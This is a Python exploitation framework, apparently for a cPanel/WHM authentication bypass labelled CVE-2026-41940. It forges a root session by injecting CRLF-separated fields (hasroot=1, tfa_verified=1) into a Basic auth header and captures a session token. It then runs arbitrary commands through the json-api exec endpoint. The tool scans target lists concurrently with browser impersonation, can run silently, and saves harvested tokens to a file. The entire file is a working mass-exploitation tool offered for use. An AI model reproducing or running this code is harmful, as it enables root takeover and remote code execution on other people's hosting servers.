import argparse
import asyncio
import base64
import dataclasses
import datetime
import json
import pathlib
import re
import sys
import time
from urllib.parse import urljoin, urlsplit, unquote
from curl_cffi.requests import AsyncSession

CPANEL_VERSION_REGEX = re.compile(r'"version"\s*:\s*"([^"]+)"')
TOKEN_EXTRACTION_REGEX = re.compile(r"/(cpsess\d+)/")

class Console:
    reset = "\033[0m"
    bold = "\033[1m"
    colors = {
        "info": "\033[94m",
        "success": "\033[92m",
        "warn": "\033[93m",
        "error": "\033[91m"
    }

    def __init__(self, silent: bool = False):
        self.silent = silent

    def _emit(self, level: str, symbol: str, message: str):
        if not self.silent:
            color = self.colors.get(level, "")
            timestamp = datetime.datetime.now().strftime("%H:%M:%S")
            sys.stdout.write(f"[{timestamp}] [{color}{symbol}{self.reset}] {message}\n")

    def info(self, message: str):
        self._emit("info", "*", message)

    def success(self, message: str):
        self._emit("success", "+", f"{self.colors['success']}{message}{self.reset}")

    def warning(self, message: str):
        self._emit("warn", "!", message)

    def error(self, message: str):
        self._emit("error", "-", message)

@dataclasses.dataclass(frozen=True)
class CampaignConfig:
    concurrency_limit: int
    connection_timeout: float
    request_timeout: float
    impersonation_profile: str
    verify_ssl: bool

@dataclasses.dataclass
class TargetContext:
    original_url: str
    canonical_url: str = ""
    session_cookie: str = ""
    auth_token: str = ""
    is_vulnerable: bool = False
    cpanel_version: str = "Unknown"

class ExploitEngine:
    def __init__(self, config: CampaignConfig):
        self.config = config

    async def execute_exploit_chain(self, session: AsyncSession, target: TargetContext) -> None:
        await self._discover_canonical_url(session, target)
        if not target.canonical_url:
            return

        await self._mint_stealth_preauth_cookie(session, target)
        if not target.session_cookie:
            return

        await self._inject_crlf_payload(session, target)
        if not target.auth_token:
            return

        await self._trigger_cache_rebuild(session, target)
        await self._verify_root_access(session, target)

    async def _discover_canonical_url(self, session: AsyncSession, target: TargetContext) -> None:
        try:
            probe_url = urljoin(target.original_url, "/openid_connect/cpanelid")
            response = await session.get(probe_url, allow_redirects=False)
            
            if response.status_code == 307 and "location" in response.headers:
                location = response.headers["location"]
                parsed_location = urlsplit(location)
                target.canonical_url = f"{parsed_location.scheme}://{parsed_location.netloc}"
            else:
                target.canonical_url = target.original_url
        except Exception:
            target.canonical_url = target.original_url

    async def _mint_stealth_preauth_cookie(self, session: AsyncSession, target: TargetContext) -> None:
        try:
            login_url = urljoin(target.canonical_url, "/login/")
            response = await session.get(login_url, allow_redirects=False)
            
            raw_cookie = response.cookies.get("whostmgrsession") or response.cookies.get("cpsession")
            if not raw_cookie:
                cookie_header = response.headers.get("set-cookie", "")
                match = re.search(r'(?:whostmgrsession|cpsession)=([^;,\s]+)', cookie_header, re.IGNORECASE)
                if match:
                    raw_cookie = match.group(1)

            if raw_cookie:
                decoded_cookie = unquote(raw_cookie)
                target.session_cookie = decoded_cookie.split(",", 1)[0] if "," in decoded_cookie else decoded_cookie

        except Exception:
            pass

    async def _inject_crlf_payload(self, session: AsyncSession, target: TargetContext) -> None:
        try:
            payload = (
                "root:x\r\n"
                "successful_internal_auth_with_timestamp=9999999999\r\n"
                "user=root\r\n"
                "tfa_verified=1\r\n"
                "hasroot=1"
            )
            encoded_payload = base64.b64encode(payload.encode()).decode()
            
            headers = {"Authorization": f"Basic {encoded_payload}"}
            cookies = {"whostmgrsession": target.session_cookie}

            response = await session.get(
                urljoin(target.canonical_url, "/"),
                headers=headers,
                cookies=cookies,
                allow_redirects=False
            )

            if response.status_code == 307 and "location" in response.headers:
                match = TOKEN_EXTRACTION_REGEX.search(response.headers["location"])
                if match:
                    target.auth_token = match.group(1)

        except Exception:
            pass

    async def _trigger_cache_rebuild(self, session: AsyncSession, target: TargetContext) -> None:
        try:
            trigger_url = urljoin(target.canonical_url, "/scripts2/listaccts")
            cookies = {"whostmgrsession": target.session_cookie}
            await session.get(trigger_url, cookies=cookies, allow_redirects=False)
        except Exception:
            pass

    async def _verify_root_access(self, session: AsyncSession, target: TargetContext) -> None:
        try:
            verify_url = urljoin(target.canonical_url, f"/{target.auth_token}/json-api/version")
            cookies = {"whostmgrsession": target.session_cookie}
            
            response = await session.get(verify_url, cookies=cookies, allow_redirects=False)
            
            if response.status_code == 200:
                match = CPANEL_VERSION_REGEX.search(response.text)
                if match:
                    target.cpanel_version = match.group(1)
                    target.is_vulnerable = True

        except Exception:
            pass

class PostExploitation:
    @staticmethod
    async def execute_command(session: AsyncSession, target: TargetContext, command: str) -> str:
        if not target.is_vulnerable:
            return ""
        
        try:
            endpoint = urljoin(target.canonical_url, f"/{target.auth_token}/json-api/exec")
            cookies = {"whostmgrsession": target.session_cookie}
            params = {"command": command}
            
            response = await session.get(endpoint, params=params, cookies=cookies, allow_redirects=False)
            
            if response.status_code == 200:
                data = response.json()
                return data.get("data", {}).get("output") or data.get("output") or str(data)
            return str(response.status_code)
        except Exception as error:
            return str(error)

async def process_target(target_url: str, config: CampaignConfig, command: str, console: Console) -> dict:
    if not target_url.startswith(("http://", "https://")):
        target_url = f"https://{target_url}"
        
    target = TargetContext(original_url=target_url)
    engine = ExploitEngine(config)
    timeout_tuple = (config.connection_timeout, config.request_timeout)
    
    try:
        async with AsyncSession(
            impersonate=config.impersonation_profile,
            verify=config.verify_ssl,
            timeout=timeout_tuple,
            max_clients=1
        ) as session:
            await engine.execute_exploit_chain(session, target)
            
            result = {
                "target": target.original_url,
                "vulnerable": target.is_vulnerable,
                "version": target.cpanel_version,
                "token": target.auth_token,
                "timestamp": datetime.datetime.now(datetime.timezone.utc).isoformat()
            }
            
            if target.is_vulnerable:
                output_str = f"{target.canonical_url} (v{target.cpanel_version}) | Token: {target.auth_token}"
                if command:
                    cmd_output = await PostExploitation.execute_command(session, target, command)
                    clean_output = cmd_output.strip().replace('\n', ' ')
                    result["command_output"] = cmd_output.strip()
                    output_str += f" | RCE: {clean_output[:100]}"
                console.success(output_str)
            else:
                console.error(f"{target.original_url} - Not vulnerable")
                
            return result

    except Exception as error:
        console.warning(f"{target_url} - Connection failed ({type(error).__name__})")
        return {
            "target": target_url,
            "vulnerable": False,
            "error": str(error)
        }

async def target_generator(targets: list[str], filepath: pathlib.Path | None):
    seen = set()
    
    for url in targets:
        clean_url = url.strip()
        if clean_url and clean_url not in seen:
            seen.add(clean_url)
            yield clean_url
            
    if filepath and filepath.exists():
        with filepath.open("r", encoding="utf-8") as file:
            for line in file:
                clean_url = line.strip()
                if clean_url and not clean_url.startswith("#") and clean_url not in seen:
                    seen.add(clean_url)
                    yield clean_url

async def run_campaign(args: argparse.Namespace, console: Console) -> None:
    config = CampaignConfig(
        concurrency_limit=args.concurrency,
        connection_timeout=args.connect_timeout,
        request_timeout=args.timeout,
        impersonation_profile="chrome",
        verify_ssl=args.verify_ssl
    )
    
    results = []
    semaphore = asyncio.Semaphore(config.concurrency_limit)
    
    async def bounded_scan(url: str):
        async with semaphore:
            result = await process_target(url, config, args.command, console)
            results.append(result)

    tasks = []
    async for url in target_generator(args.target or [], args.target_file):
        tasks.append(asyncio.create_task(bounded_scan(url)))
        
    if tasks:
        await asyncio.gather(*tasks)
        
    if args.output:
        with args.output.open("w", encoding="utf-8") as output_file:
            json.dump(results, output_file, indent=2)
        console.info(f"Campaign results saved to {args.output}")

def parse_arguments() -> argparse.ArgumentParser:
    parser = argparse.ArgumentParser(description="CVE-2026-41940 Exploitation Framework")
    parser.add_argument("-u", "--target", action="append", help="Single target URL")
    parser.add_argument("-l", "--target-file", type=pathlib.Path, help="File containing list of targets")
    parser.add_argument("-o", "--output", type=pathlib.Path, help="Output JSON file path")
    parser.add_argument("-c", "--command", type=str, default="", help="Command to execute upon successful bypass")
    parser.add_argument("-t", "--concurrency", type=int, default=20, help="Number of concurrent workers")
    parser.add_argument("--timeout", type=float, default=15.0, help="Global request timeout")
    parser.add_argument("--connect-timeout", type=float, default=5.0, help="Socket connection timeout")
    parser.add_argument("--verify-ssl", action="store_true", help="Enforce TLS certificate validation")
    parser.add_argument("-s", "--silent", action="store_true", help="Suppress terminal output (requires -o)")
    return parser

if __name__ == "__main__":
    cli_args = parse_arguments().parse_args()
    console = Console(silent=cli_args.silent)
    
    if not cli_args.target and not cli_args.target_file:
        console.warning("No targets provided. Use -u or -l")
        sys.exit(1)
        
    if cli_args.silent and not cli_args.output:
        console.silent = False
        console.warning("Silent mode requires an output file (-o)")
        
    try:
        console.info(f"Initiating with {cli_args.concurrency} concurrent workers")
        asyncio.run(run_campaign(cli_args, console))
    except KeyboardInterrupt:
        console.warning("Aborted")
        sys.exit(0)
